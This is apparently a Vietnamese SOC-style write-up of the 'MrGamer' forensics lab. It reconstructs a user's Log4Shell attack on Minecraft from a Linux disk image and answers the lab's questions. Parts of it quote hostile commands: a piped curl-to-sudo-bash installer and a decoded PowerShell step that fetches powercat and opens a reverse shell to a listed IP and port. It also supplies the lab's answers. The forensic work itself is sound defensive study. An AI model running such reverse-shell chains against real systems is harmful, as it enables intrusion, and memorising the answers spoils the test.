# MrGamer Lab
## 1. Bối cảnh 

Bài Lab cung cấp một ảnh hệ thống Linux của một người dùng thích chơi game và trò chuyện với bạn bè. Trong các artifact của hệ thống có những hoạt động đáng ngờ được ghi nhận.

Nhiệm vụ của mình là đóng vai chuyên viên SOC: phân tích ảnh hệ thống để phát hiện các bất thường, dựng lại hành vi của người dùng và lần theo các dấu vết số, đồng thời trả lời các câu hỏi theo ngữ cảnh dựa trên bằng chứng thu được từ hệ thống bị xâm nhập. Công cụ sử dụng trong bài: CyberChef, DCode, DB Browser for SQLite, Unfurl, Arsenal Image Mounter, Autopsy.

## 2. Điều tra

### Q1: What is the name of the utility or library for which the user was exploring exploits?

- Đầu tiên, sau khi nạp ảnh đĩa `LenovoFinal.E01` vào Autopsy, mình truy cập vào `/home/rafael/.bash_history` để xem lịch sử các câu lệnh mà người dùng `rafael` đã chạy trên terminal.

<img width="1912" height="972" alt="image" src="https://github.com/user-attachments/assets/670ae5cb-500b-4e00-b13b-f4899854c99f" />

- Quan sát chuỗi lệnh bên trong cho thấy `rafael` đã cố tình gỡ bỏ OpenJDK 11 để hạ cấp xuống `openjdk-8-jdk`, clone công cụ tạo máy chủ chuyển hướng LDAP `marshalsec`, tải script `powercat.ps1` và clone kho mã khai thác `https://github.com/xiajun325/apache-log4j-rce-poc.git` (sau đó biên dịch file `Log4jRCE.java`).

- Tiếp theo, mình mở thư mục `/home/rafael/` trên Autopsy thì thấy xuất hiện thư mục `minecraft` nằm ngay cạnh các thư mục mã khai thác vừa clone, cho thấy hệ thống mục tiêu mà người dùng nhắm tới là máy chủ trò chơi Minecraft (chạy trên nền tảng Java).

- Để kiểm chứng chéo qua trình duyệt, mình tìm đến đường dẫn `/home/rafael/snap/firefox/common/.mozilla/firefox/mcrcm1xn.default/` (do Firefox trên bản Ubuntu này được cài dưới dạng gói Snap), export đồng thời hai file `places.sqlite` và `places.sqlite-wal` ra ngoài rồi mở bằng DB Browser for SQLite.

- Kiểm tra bảng `moz_places`, mình thấy rõ lịch sử người dùng liên tục tìm kiếm và đọc tài liệu khai thác như `hack minecraft log4j`, `metasploit log4j` và bài viết Exploit-DB *"Apache Log4j 2 - Remote Code Execution (RCE)"*.

<img width="1917" height="1020" alt="image" src="https://github.com/user-attachments/assets/c2d7222f-3612-42fb-a332-ac14c601e790" />

- Tổng hợp dữ liệu từ cả lịch sử dòng lệnh lẫn trình duyệt và đối chiếu với gợi ý `***4*`, mình loại trừ `minecraft`  và `marshalsec`/`metasploit`  để chốt thư viện bị khai thác lỗ hổng là `log4j`.

### Q2: What is the version ID number of the operating system on the machine?

- Để xác định số phiên bản hệ điều hành trên máy của kẻ tấn công (`LenovoFinal.E01`), mình kiểm tra các tệp cấu hình hệ thống lưu thông tin bản phân phối Linux trên Autopsy.

- Ban đầu khi kiểm tra `/etc/os-release`, tệp này chỉ có kích thước `21` byte do đây là một liên kết mềm (symbolic link) trỏ tới tệp cấu hình gốc nằm ở `/usr/lib/os-release`.

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/556b9dce-86ce-4d60-ae60-6ecf0faa3784" />

- Tiếp theo, mình điều hướng theo đường dẫn `/vol_vol5/usr/lib` trên cây thư mục bên trái và chọn tệp `os-release` (dung lượng `373` byte) trong bảng `Listing`.

<img width="1917" height="1020" alt="image" src="https://github.com/user-attachments/assets/7eac9526-6cca-4b78-a5b3-2d517db7d800" />

- Quan sát khung xem nội dung `Data Content` ở tab `Text`, tệp hiển thị đầy đủ thông tin hệ điều hành là `PRETTY_NAME="Ubuntu 21.10"`, `VERSION="21.10 (Impish Indri)"` và trường `VERSION_ID="21.10"`.


### Q3: What is the hostname of the computer?

- Trên hệ điều hành Ubuntu, hostname của máy tính được lưu trữ trực tiếp bên trong tệp cấu hình hệ thống `/etc/hostname`.

- Tiếp theo mình điều hướng theo đường dẫn `/vol_vol5/etc` và bấm chọn tệp `hostname` (dung lượng `14` byte) trong bảng `Listing`.

<img width="1917" height="1016" alt="image" src="https://github.com/user-attachments/assets/44c47db4-7cee-467b-8738-4ee2538fd2e8" />

- Quan sát khung xem nội dung `Data Content` ở tab `Text` mình thấy tệp hiển thị chuỗi ký tự `rshell-lenovo`.

### Q4: What is one anime that the user likes?

- Để tìm hiểu sở thích cá nhân của người dùng (`rafael`), mình kiểm tra dữ liệu email lưu trữ cục bộ của ứng dụng Mozilla Thunderbird trên phân vùng `vol5` tại đường dẫn `/home/rafael/.thunderbird/vrvcx2qf.default-release/`.

<img width="1917" height="1016" alt="image" src="https://github.com/user-attachments/assets/e0d8dfbc-f12b-4b1a-8db5-6323e539c8ab" />

- Mình trích xuất tệp cơ sở dữ liệu chỉ mục toàn văn `global-messages-db.sqlite` từ Autopsy ra ngoài và mở bằng công cụ DB Browser for SQLite.

- Tại thẻ `Execute SQL`, mình thực thi câu truy vấn tìm kiếm từ khóa `anime` trong cả tiêu đề (`c1subject`) lẫn nội dung thư (`c0body`) của bảng `messagesText_content`:

  -  `SELECT docid, c3author, c1subject`
  - `FROM messagesText_content`
  - `WHERE c1subject LIKE '%anime%' OR c0body LIKE '%anime%';`

<img width="1917" height="975" alt="image" src="https://github.com/user-attachments/assets/03c84e07-3d28-450c-8916-c37807cb2061" />

- Truy vấn trả về 2 bản ghi từ Twitter: bản ghi docid 70 là thông báo về tiền điện tử, trong khi bản ghi docid 69 có tiêu đề đầy đủ hiển thị ở khung Edit Database Cell là Attack on Titan Wiki Tweeted: `New Attack on Titan illustration`.

### Q5: What is the UUID for the attacker's Minecraft account?

- Để xác định mã định danh duy nhất (UUID) của tài khoản Minecraft mà kẻ tấn công (`rafael`) sử dụng, mình kiểm tra thư mục dữ liệu trò chơi tại đường dẫn `/vol_vol5/home/rafael/.minecraft` trên Autopsy.
- Đầu tiên, khi mở tệp `launcher_accounts.json` (dung lượng `2818` byte), khung `Data Content` hiển thị thông tin tài khoản Xbox đang đăng nhập với tên nhân vật (`name`) là `n30forever` và mã rút gọn (`id`) là `8b0dec19b463477e9548eef20c861492`.

<img width="1917" height="1017" alt="image" src="https://github.com/user-attachments/assets/980a3c7d-2f36-4955-bcf6-7515d470fdf6" />

- Tiếp theo, mình kiểm tra tệp `usercache.json` (dung lượng `109` byte) nằm cùng thư mục để lấy chuỗi UUID theo định dạng chuẩn có dấu gạch ngang:

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/cf01a49e-6915-4607-85b4-4ae63052a301" />

- Nội dung tệp `usercache.json` ghi nhận đầy đủ cặp giá trị `"name":"n30forever"` và `"uuid":"8b0dec19-b463-477e-9548-eef20c861492"`.

### Q6: What networking/VPN tool did the user install on the machine via the terminal? (one word, as it appears in the install command)

- Để xác định công cụ mạng hoặc VPN mà kẻ tấn công (`rafael`) đã cài đặt thủ công qua giao diện dòng lệnh, mình kiểm tra tệp lịch sử lệnh tại đường dẫn `/vol_vol5/home/rafael/.bash_history` trên Autopsy.

<img width="1917" height="990" alt="image" src="https://github.com/user-attachments/assets/1448e393-3ffc-44ae-911a-c07c4b7c908b" />

- Trong danh sách các câu lệnh được thực thi, mình phát hiện dòng lệnh tải và chạy trực tiếp kịch bản cài đặt ZeroTie bằng quyền quản trị: ` curl -s [https://install.zerotier.com](https://install.zerotier.com) | sudo bash`.

### Q7: What was the earliest (oldest) password issued for the guest Wi-Fi, according to the user's emails?

- Để tìm mật khẩu Wi-Fi khách được cấp sớm nhất trong hộp thư của kẻ tấn công, mình tiếp tục sử dụng tệp cơ sở dữ liệu của Thunderbird (`global-messages-db.sqlite`) trên công cụ DB Browser for SQLite.

- Tại thẻ `Execute SQL`, mình kết hợp bảng nội dung `messagesText_content` với bảng `messages` (chứa dấu thời gian `date` tính bằng micro-giây) để lọc các email liên quan đến mạng Wi-Fi khách và sắp xếp theo thứ tự thời gian tăng dần (`ORDER BY m.date ASC`):

<img width="1917" height="1018" alt="image" src="https://github.com/user-attachments/assets/bea8db63-8633-4f1d-a791-9e385fb3427d" />

- Truy vấn trả về 11 bản ghi gửi từ eply@champlain.edu với tiêu đề `Visitor account receipt for rafaelshell24@gmail.com`. Quan sát nội dung bản ghi đầu tiên cũ nhất mình thấy thông tin cấp quyền truy cập mạng ChamplainGuest cho tài khoản rafaelshell24@gmail.com ghi nhận mật khẩu là `093483` .

### Q8: The user watched a video that premiered on Dec 11th, 2021. How many views did it have when they watched it on February 9th?

- Để xác định số lượt xem của video YouTube công chiếu ngày `Dec 11, 2021` tại thời điểm người dùng xem vào ngày `09/02/2022`, trước tiên mình kiểm tra mục `Web History` trên Autopsy và ghi nhận người dùng đã truy cập đường dẫn `https://www.youtube.com/watch?v=7qoPDq41xhQ` (tiêu đề `CVE-2021-44228 - Log4j - MINECRAFT VULNERABLE!`) vào lúc `2022-02-09 11:07:05 ICT`.

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/0afdbc96-72da-4595-b932-c68a72ccb2d2" />

- Vì lịch sử trình duyệt không lưu các thông số động trên giao diện trang web và video này còn được mở lại vào các ngày sau đó, mình chuyển sang kiểm tra thư mục ảnh chụp màn hình mặc định của người dùng tại `/vol_vol5/home/rafael/Pictures` để đối chiếu dữ liệu tại đúng thời điểm xem.

<img width="1917" height="985" alt="image" src="https://github.com/user-attachments/assets/cc710051-e1db-4574-9e62-92e3d5a37593" />

- Trong bức ảnh chụp màn hình ngày `09/02/2022` ghi lại cửa sổ trình duyệt đang phát video `https://www.youtube.com/watch?v=7qoPDq41xhQ`, dòng thông tin ngay bên dưới tiêu đề video hiển thị rõ `265,342 views • Premiered Dec 11, 2021`.

<img width="1755" height="897" alt="image" src="https://github.com/user-attachments/assets/00587e1e-a712-4317-858b-97b70b850a80" />

### Q9: What is the new channel name for the YouTuber whose cookbook is shown on the device?

- Khi kiểm tra các thư mục lưu trữ thông thường của người dùng như `Pictures` không thấy hình ảnh cuốn sách nấu ăn nào, mình chuyển sang kiểm tra bộ nhớ đệm hình thu nhỏ của môi trường desktop GNOME tại đường dẫn `/vol_vol5/home/rafael/.cache/thumbnails/` trên Autopsy .

<img width="1917" height="1017" alt="image" src="https://github.com/user-attachments/assets/c7acc248-2157-48ff-9ce9-42a8ba597f87" />

- Duyệt qua các tệp hình thu nhỏ trong bộ nhớ đệm, mình phát hiện một bức ảnh chụp kệ đặt cuốn sách dạy nấu ăn bìa cứng `Binging with Babish` của tác giả Andrew Rea.
- Sau đó mình có tìm hiểu thì biết được kênh YouTube `Binging with Babish` của tác giả cuốn sách đã được đổi tên thành `Babish Culinary Universe` vào năm 2021.

### Q10: What is the module with the highest installed version for the chat application with the mascot Wumpus?

- Ứng dụng trò chuyện có linh vật Wumpus mà đề bài đề cập đến đó chính là `Discord`. Để kiểm tra phiên bản các mô-đun đã cài đặt của ứng dụng này trên hệ thống, mình điều hướng tới thư mục cấu hình người dùng tại đường dẫn `/vol_vol5/home/rafael/.config/discord/0.0.16/modules/` trên Autopsy.

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/3c8daedc-1a31-42fe-9aac-ca24f859d48e" />

- Tại tệp `installed.json` tại tab `Text` , danh sách phiên bản các mô-đun hiển thị thì `discord_voice` chính là module có phiên bản cao nhất (`5`).

### Q11: According to Windows, what was the temperature in Fahrenheit on February 11th, 2022, at 6:30 PM?

- Trong quá trình kiểm tra thư mục chứa mã khai thác của kẻ tấn công tại đường dẫn `/vol_vol5/home/rafael/marshalsec/poc` trên Autopsy cho thấy có nhiều ảnh chụp màn hình giao diện hệ điều hành Windows 11 được lưu lại trong quá trình thử nghiệm tấn công.

<img width="1917" height="1020" alt="image" src="https://github.com/user-attachments/assets/f759b494-9c0a-4705-adb5-73bab1abe0e7" />

- Mình mở tệp ảnh chụp màn hình giao diện Windows 11 ghi nhận ngày `2/11/2022` (February 11th, 2022), quan sát tiện ích thời tiết ở góc dưới bên trái thanh Taskbar của Windows, nhiệt độ hiển thị tại thời điểm này là `45°F`.

<img width="1190" height="662" alt="image" src="https://github.com/user-attachments/assets/1155cd81-d88b-4d0c-9fb6-37e6781aaa8b" />

### Q12: What is the upload date of the second YouTube video on the channel from which the user downloaded a YouTube video?

- Mình kiểm tra thư mục tải xuống tại `/vol_vol5/home/rafael/Downloads` và mục `Web Downloads` trên Autopsy, mình phát hiện tệp `Rick Astley - Never Gonna Give You Up (Official Music Video).wav` được tải về vào lúc `2022-02-13 06:32:06 ICT` thông qua dịch vụ chuyển đổi video YouTube `mitchell61.oceansaver.in`.

<img width="1917" height="1017" alt="image" src="https://github.com/user-attachments/assets/e3e2c3bd-6586-44e8-9cb1-5cb1e345f5e1" />

<img width="1917" height="713" alt="image" src="https://github.com/user-attachments/assets/bd95138e-4f19-4c50-b45c-734576ad3ac8" />


- Đối chiếu mục `Web History` ngay trước thời điểm tải tệp, hệ thống ghi nhận người dùng đã truy cập trực tiếp đường dẫn `https://www.youtube.com/watch?v=dQw4w9WgXcQ` vào lúc `2022-02-13 06:31:44 ICT` (trước khi chuyển sang công cụ `loader.to` để trích xuất âm thanh):

<img width="1916" height="983" alt="image" src="https://github.com/user-attachments/assets/daa4e866-c076-4527-b46a-6cdcba823f17" />

- Sau khi tìm hiểu thì mình biết được video `dQw4w9WgXcQ` thuộc kênh YouTube chính thức của `Rick Astley`  và video thứ 2 của kênh này được đăng tải vào `2009-10-25`.

### Q13: In the system's Minecraft version manifest (version_manifest_v2.json), read the SHA-1 hash listed for the version named in the manifest's latest.snapshot field. What is it?

- Để kiểm tra thông tin danh mục phiên bản Minecraft trên hệ thống, mình điều hướng tới đường dẫn `/vol_vol5/home/rafael/.minecraft/versions/version_manifest_v2.json` trên Autopsy.

- Sau đó mình đọc nội dung tệp `version_manifest_v2.json`, trường `"latest.snapshot"` khai báo tên phiên bản thử nghiệm mới nhất là `22w06a`, đi kèm thông tin chi tiết trong mảng `"versions"`:

<img width="1917" height="981" alt="image" src="https://github.com/user-attachments/assets/19159e8f-5f52-4dc6-bfc2-b9ab6ab96b96" />

### Q14: What were the three flags and their values that were passed to Powercat?

- Để tìm tham số thực thi của công cụ Powercat trong chuỗi tấn công Log4Shell, mình kiểm tra thư mục xây dựng payload của kẻ tấn công tại đường dẫn `/vol_vol5/home/rafael/marshalsec/poc/` trên Autopsy và mở tệp mã nguồn khai thác `Log4jRCE.java`

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/5bf8cb50-1818-4b52-a058-4bd2114123a2" />

- Trong khối khởi tạo tĩnh (`static`) của tệp `Log4jRCE.java`, mình thấy được kẻ tấn công thực thi lệnh PowerShell đã được mã hóa qua tham số `powershell.exe -enc <Base64>`:

- Sau đó mình đưa chuỗi Base64 trích xuất được vào CyberChef và áp dụng lần lượt hai thao tác `From Base64` và `Decode text` với chuẩn mã hóa `UTF-16LE (1200)` (định dạng chuẩn của `-EncodedCommand` trong PowerShell), nội dung giải mã cho thấy hệ thống nạn nhân tải tệp `powercat.ps1` qua `DownloadString` và gọi thực thi với 3 tham số: `-c 192.168.191.253`, `-p 4444`, `-e cmd`.

<img width="1540" height="537" alt="image" src="https://github.com/user-attachments/assets/8df0a210-f397-4a19-acad-431f2c532e75" />

### Q15: In the player's oldest Minecraft save (earliest creation timestamp), how many distinct dimensions did the player visit, including the Overworld? (numeric)

- Mình kiểm tra thư mục lưu trữ thế giới Minecraft tại đường dẫn `/vol_vol5/home/rafael/.minecraft/saves` trên Autopsy, hệ thống ghi nhận hai bản lưu gồm `New World` (tạo lúc `2022-02-01 12:13:01 ICT`) và `1_1_8 world` (tạo lúc `2022-02-04 10:09:18 ICT`). Như vậy, `New World` là bản lưu cũ nhất.

<img width="1917" height="990" alt="image" src="https://github.com/user-attachments/assets/4a7253d9-b547-4b95-8cbc-8d8967428539" />

- Sau đó mìn mở rộng thư mục `New World`, mặc dù có các thư mục mặc định `DIM-1` (The Nether) và `DIM1` (The End), nhưng cả hai đều không có thư mục con `region` chứa dữ liệu địa hình và không có thay đổi nào kể từ thời điểm tạo thế giới (`2022-02-01 12:13:26 ICT`).

<img width="1917" height="980" alt="image" src="https://github.com/user-attachments/assets/51f1270e-11eb-485c-bb11-73097490ec72" />

- Mình tiếp tục tiến hành đối chiếu tệp tiến trình người chơi bên trong `/vol_vol5/home/rafael/.minecraft/saves/New World/advancements/`, dữ liệu chỉ ghi nhận các hoạt động thu thập tài nguyên cơ bản trên mặt đất (`has_log`, `has_planks`, `has_stick`, `has_snowball`), hoàn toàn không có tiến trình bước sang The Nether hay The End:

<img width="1917" height="985" alt="image" src="https://github.com/user-attachments/assets/a0284e4d-3702-4e90-bcb1-2b9e403c60d1" />

- Từ bằng chứng trên, mình kết luận tổng số chiều không gian riêng biệt mà người chơi đã đặt chân tới (tính cả Overworld) là `1`.

### Q16: What is the mojangClientToken stored in the Keystore?

